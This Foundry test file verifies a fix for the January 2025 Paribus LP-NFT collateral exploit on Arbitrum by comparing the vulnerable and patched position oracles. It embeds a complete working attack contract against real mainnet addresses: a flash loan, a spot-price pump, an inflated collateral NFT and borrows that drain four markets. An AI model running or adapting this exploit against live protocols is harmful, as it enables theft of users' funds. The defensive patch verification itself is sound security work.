// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";
import {IERC20, IAaveFlashloan, Uni_Router_V3} from "./../interface.sol";

// Patch verification for the Paribus LP-NFT collateral exploit (Arbitrum, Jan 2025).
//
// The fix (patch/fix.diff): NFPOracle.getPriceByPositionData() no longer splits a
// position's liquidity at the pool's spot price (Algebra globalState() / Uniswap slot0()).
// It derives sqrtRatioX96 from the same oracle USD prices it already uses to value the two
// tokens, so pumping the pool inside the transaction no longer changes the position's value.
//
// The vulnerable code runs in the Camelot position oracle 0x4828...fcbf, an
// AlgebraV1PriceOracle that the verified ArbitrumPriceOracle (0xa185...0bCe) deployed from
// its constructor. 0x4828... itself is not verified on Arbiscan, but its runtime is exactly
// the AlgebraV1PriceOracle compiled from ArbitrumPriceOracle's verified source (solc 0.5.17,
// optimizer 200 runs). patch/runtime/<address>.hex is that contract compiled the same way
// from the patched files in patch/src/ (no immutables in 0.5.17, same storage layout).
//
// Run offline: _shared/run_poc.sh 2025-01-Paribus_exp --match-path test/Paribus_patch.sol -vv

interface ICamelotRouterP {
    struct ExactInputSingleParams {
        address tokenIn;
        address tokenOut;
        address recipient;
        uint256 deadline;
        uint256 amountIn;
        uint256 amountOutMinimum;
        uint160 limitSqrtPrice;
    }

    function exactInputSingle(ExactInputSingleParams calldata params) external payable returns (uint256 amountOut);
}

interface ICamelotNFPMP {
    struct MintParams {
        address token0;
        address token1;
        int24 tickLower;
        int24 tickUpper;
        uint256 amount0Desired;
        uint256 amount1Desired;
        uint256 amount0Min;
        uint256 amount1Min;
        address recipient;
        uint256 deadline;
    }

    function mint(MintParams calldata params)
        external
        payable
        returns (uint256 tokenId, uint128 liquidity, uint256 amount0, uint256 amount1);
    function approve(address to, uint256 tokenId) external;
}

interface IPNFTP {
    function mint(uint256 tokenId) external;
}

interface IPTokenP {
    function borrow(uint256) external returns (uint256);
    function getCash() external view returns (uint256);
}

interface IComptrollerNFTP {
    function enterNFTMarkets(address[] calldata pNFTTokens) external;
}

interface INFPOracleP {
    function getPositionPrice(uint256 tokenId) external view returns (uint256);
}

interface IAggregatorOracleP {
    function getTokenPrice(address token, uint256 decimals) external view returns (uint256);
}

IAaveFlashloan constant AAVE = IAaveFlashloan(0x794a61358D6845594F94dc1DB02A252b5b4814aD);
ICamelotRouterP constant CAMELOT_ROUTER = ICamelotRouterP(0x1F721E2E82F6676FCE4eA07A5958cF098D339e18);
Uni_Router_V3 constant UNI_ROUTER = Uni_Router_V3(0xE592427A0AEce92De3Edee1F18E0157C05861564);
ICamelotNFPMP constant CAMELOT_NFPM = ICamelotNFPMP(0x00c7f3082833e796A5b3e4Bd59f6642FF44DCD15);
IComptrollerNFTP constant COMPTROLLER_NFT = IComptrollerNFTP(0x712E2B12D75fe092838A3D2ad14B6fF73d3fdbc9);
address constant PNFT = 0xa26B6Df27F520017a2F0A5b0C0aA9C97D05f1f26;
IERC20 constant WBTC = IERC20(0x2f2a2543B76A4166549F7aaB2e75Bef0aefC5B0f);
IERC20 constant USDT = IERC20(0xFd086bC7CD5C481DCC9C85ebE478A1C0b69FCbb9);
IERC20 constant PBX = IERC20(0xbAD58ed9b5f26A002ea250D7A60dC6729a4a2403);
IERC20 constant ARB = IERC20(0x912CE59144191C1204E64559FE8253a0e49E6548);
IPTokenP constant P_ETH = IPTokenP(0xAffd437801434643B734D0B2853654876F66f7D7);
IPTokenP constant P_ARB = IPTokenP(0xFc2737a742A741d13fE6326011a78cd881dE3Eb9);
IPTokenP constant P_WBTC = IPTokenP(0x1c762E00f1D9317a4214d22b2576995C427F61c9);
IPTokenP constant P_USDT = IPTokenP(0xFB1dcFc67cC496Eb0cC592050AF7Fdf3bF3b5C13);
address constant AGGREGATOR = 0xa185a8c0929D473f2d0d2A132c4464fc01380bCe;
address constant CAMELOT_POSITION_ORACLE = 0x48288207b349CB1Aa9fDFcADa0cbbBd1B946fcbf;

/// The DeFiHackLabs attack from test/Paribus_exp.sol (ParibusExploit.executeOperation),
/// moved into its own contract so it can run against both versions. Constants unchanged.
contract ParibusAttacker {
    function run() external {
        AAVE.flashLoanSimple(address(this), address(USDT), 3093209807085, bytes(""), 0);
    }

    function executeOperation(address, uint256, uint256, address, bytes calldata) external returns (bool) {
        USDT.approve(address(CAMELOT_ROUTER), type(uint256).max);
        PBX.approve(address(CAMELOT_ROUTER), type(uint256).max);
        WBTC.approve(address(UNI_ROUTER), type(uint256).max);
        USDT.approve(address(CAMELOT_NFPM), type(uint256).max);
        PBX.approve(address(CAMELOT_NFPM), type(uint256).max);

        // 1. pump the PBX/USDT pool: 1,000,000 USDT -> PBX
        CAMELOT_ROUTER.exactInputSingle(
            ICamelotRouterP.ExactInputSingleParams(address(USDT), address(PBX), address(this), 1737200705, 1000000000000, 0, 0)
        );
        // 2. mint the wide-range LP NFT at the pumped price
        CAMELOT_NFPM.mint(
            ICamelotNFPMP.MintParams(
                address(PBX), address(USDT), -870000, 870000, 789722754473453300405586192, 500000000000, 0, 0, address(this), 1737200720
            )
        );
        CAMELOT_NFPM.approve(PNFT, 224023);
        // 3. deposit it as collateral
        address[] memory markets = new address[](1);
        markets[0] = PNFT;
        COMPTROLLER_NFT.enterNFTMarkets(markets);
        IPNFTP(PNFT).mint(224023);
        // 4. borrow four markets against it
        P_ETH.borrow(12599960598441767978);
        P_ARB.borrow(6510273280264926258675);
        P_WBTC.borrow(36729789);
        P_USDT.borrow(3924210566);
        // 5. unwind PBX and WBTC into USDT
        CAMELOT_ROUTER.exactInputSingle(
            ICamelotRouterP.ExactInputSingleParams(address(PBX), address(USDT), address(this), 1737200705, 31033846713245530612217763, 0, 0)
        );
        UNI_ROUTER.exactInputSingle(
            Uni_Router_V3.ExactInputSingleParams(address(WBTC), address(USDT), 500, address(this), 1737200705, 36729789, 0, 0)
        );
        USDT.approve(address(AAVE), type(uint256).max);
        return true;
    }

    // the pETH market pays the borrowed ETH with a low-level call
    receive() external payable {}
}

contract ParibusPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0x48288207b349cb1aa9fdfcada0cbbbd1b946fcbf.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8547", 296_699_666);
        vm.label(CAMELOT_POSITION_ORACLE, "AlgebraV1PriceOracle");
        vm.label(AGGREGATOR, "ArbitrumPriceOracle");
        vm.label(address(USDT), "USDT");
        vm.label(address(PBX), "PBX");
    }

    function _applyPatch() internal {
        vm.etch(CAMELOT_POSITION_ORACLE, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    struct Cash {
        uint256 eth;
        uint256 arb;
        uint256 wbtc;
        uint256 usdt;
    }

    function _cash() internal view returns (Cash memory c) {
        c = Cash(P_ETH.getCash(), P_ARB.getCash(), P_WBTC.getCash(), P_USDT.getCash());
    }

    /// Control: on the original oracle the attacker drains four markets and keeps the profit.
    function test_vulnerable_spotPricedNftDrainsMarkets() public {
        Cash memory before = _cash();
        ParibusAttacker attacker = new ParibusAttacker();
        attacker.run();
        Cash memory afterC = _cash();

        emit log_named_decimal_uint("vulnerable: attacker ETH", address(attacker).balance, 18);
        emit log_named_decimal_uint("vulnerable: attacker ARB", ARB.balanceOf(address(attacker)), 18);
        emit log_named_decimal_uint("vulnerable: attacker USDT", USDT.balanceOf(address(attacker)), 6);
        emit log_named_decimal_uint("vulnerable: pETH cash lost", before.eth - afterC.eth, 18);
        assertEq(address(attacker).balance, 12599960598441767978, "pETH borrowed");
        assertEq(ARB.balanceOf(address(attacker)), 6510273280264926258675, "pARB borrowed");
        assertGt(USDT.balanceOf(address(attacker)), 10_000e6, "USDT profit after repaying Aave");
        assertEq(before.wbtc - afterC.wbtc, 36729789, "pWBTC drained");
    }

    /// Patched: the same attack. NFT #224023 is valued at ~13,162 USD (oracle price) instead of
    /// ~500,207 USD (pumped spot), so all four borrows are refused with INSUFFICIENT_LIQUIDITY
    /// (Failure(3), no payout). The attack then has no WBTC for its WBTC -> USDT swap, the
    /// router reverts with "STF" and the whole flash-loan transaction unwinds.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        Cash memory before = _cash();
        ParibusAttacker attacker = new ParibusAttacker();
        vm.expectRevert(bytes("STF"));
        attacker.run();
        Cash memory afterC = _cash();

        emit log_named_decimal_uint("patched: attacker ETH", address(attacker).balance, 18);
        emit log_named_decimal_uint("patched: attacker USDT", USDT.balanceOf(address(attacker)), 6);
        emit log_named_decimal_uint("patched: pETH cash", afterC.eth, 18);
        assertEq(address(attacker).balance, 0, "no ETH borrowed");
        assertEq(ARB.balanceOf(address(attacker)), 0, "no ARB borrowed");
        assertEq(USDT.balanceOf(address(attacker)), 0, "no USDT profit");
        assertEq(afterC.eth, before.eth, "pETH keeps its cash");
        assertEq(afterC.arb, before.arb, "pARB keeps its cash");
        assertEq(afterC.wbtc, before.wbtc, "pWBTC keeps its cash");
        assertEq(afterC.usdt, before.usdt, "pUSDT keeps its cash");
    }

    // ---- honest user -----------------------------------------------------------------

    function _mintHonestPosition(address user) internal returns (uint256 tokenId, uint256 amount0, uint256 amount1) {
        deal(address(PBX), user, 10_000_000e18);
        deal(address(USDT), user, 1_000e6);
        vm.startPrank(user);
        PBX.approve(address(CAMELOT_NFPM), type(uint256).max);
        USDT.approve(address(CAMELOT_NFPM), type(uint256).max);
        (tokenId,, amount0, amount1) = CAMELOT_NFPM.mint(
            ICamelotNFPMP.MintParams(address(PBX), address(USDT), -870000, 870000, 10_000_000e18, 1_000e6, 0, 0, user, block.timestamp)
        );
        vm.stopPrank();
    }

    /// The worth of what the user deposited, at the oracle's own token prices (18 decimals USD).
    function _depositedUsd(uint256 amount0, uint256 amount1) internal view returns (uint256) {
        uint256 price0 = IAggregatorOracleP(AGGREGATOR).getTokenPrice(address(PBX), 18);
        uint256 price1 = IAggregatorOracleP(AGGREGATOR).getTokenPrice(address(USDT), 18);
        return amount0 * price0 / 1e18 + amount1 * price1 / 1e6;
    }

    /// Patched: an honest position in the undisturbed pool is valued at what it holds, and the
    /// value no longer moves when someone pumps the pool's spot price.
    function test_patched_positionValueIgnoresSpotPump() public {
        _applyPatch();
        address user = makeAddr("lp");
        (uint256 tokenId, uint256 amount0, uint256 amount1) = _mintHonestPosition(user);
        uint256 deposited = _depositedUsd(amount0, amount1);
        uint256 valueBefore = INFPOracleP(CAMELOT_POSITION_ORACLE).getPositionPrice(tokenId);
        emit log_named_decimal_uint("honest LP: deposited (USD, oracle prices)", deposited, 18);
        emit log_named_decimal_uint("honest LP: patched oracle value", valueBefore, 18);
        assertApproxEqRel(valueBefore, deposited, 0.1e18, "honest position valued at about its deposit");

        // someone pumps the pool with the attack's 1,000,000 USDT swap
        address whale = makeAddr("whale");
        deal(address(USDT), whale, 1_000_000e6);
        vm.startPrank(whale);
        USDT.approve(address(CAMELOT_ROUTER), type(uint256).max);
        CAMELOT_ROUTER.exactInputSingle(
            ICamelotRouterP.ExactInputSingleParams(address(USDT), address(PBX), whale, block.timestamp, 1_000_000e6, 0, 0)
        );
        vm.stopPrank();

        uint256 valueAfter = INFPOracleP(CAMELOT_POSITION_ORACLE).getPositionPrice(tokenId);
        emit log_named_decimal_uint("honest LP: patched oracle value after pump", valueAfter, 18);
        assertEq(valueAfter, valueBefore, "spot pump does not change the patched valuation");
    }

    /// Patched: the NFT market still works: an honest LP NFT is accepted as collateral and the
    /// owner can borrow against it.
    function test_patched_honestNftCollateralCanBorrow() public {
        _applyPatch();
        address user = makeAddr("borrower");
        (uint256 tokenId,,) = _mintHonestPosition(user);
        uint256 value = INFPOracleP(CAMELOT_POSITION_ORACLE).getPositionPrice(tokenId);

        vm.startPrank(user);
        CAMELOT_NFPM.approve(PNFT, tokenId);
        address[] memory markets = new address[](1);
        markets[0] = PNFT;
        COMPTROLLER_NFT.enterNFTMarkets(markets);
        IPNFTP(PNFT).mint(tokenId);
        uint256 usdtBefore = USDT.balanceOf(user);
        uint256 err = P_USDT.borrow(100e6);
        vm.stopPrank();

        emit log_named_decimal_uint("borrower: NFT value", value, 18);
        emit log_named_decimal_uint("borrower: USDT borrowed", USDT.balanceOf(user) - usdtBefore, 6);
        assertEq(err, 0, "borrow accepted");
        assertEq(USDT.balanceOf(user) - usdtBefore, 100e6, "100 USDT received");
    }
}
